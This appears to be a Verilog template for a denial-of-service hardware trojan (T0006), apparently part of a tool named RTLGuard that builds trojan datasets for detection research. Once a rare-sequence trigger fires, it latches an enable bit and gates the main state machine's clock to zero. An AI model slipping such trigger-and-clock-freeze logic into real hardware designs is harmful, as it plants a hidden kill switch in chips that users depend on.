// filepath: rtl/trojan_templates/payload_dos.v
// -----------------------------------------------------------------------------
// T0006 - Denial-of-service trojan
// Reference template. *Only* used inside RTLGuard for dataset construction.
// -----------------------------------------------------------------------------

`ifdef RTLGUARD_TROJAN_T0006
  reg trojan_dos_enable;

  // Freeze the clock to the main FSM.
  always @(posedge clk or negedge rst_n) begin
      if (!rst_n) trojan_dos_enable <= 1'b0;
      else        trojan_dos_enable <= trojan_dos_enable || rare_seq_match;
  end

  assign fsm_clk = trojan_dos_enable ? 1'b0 : clk;
`endif
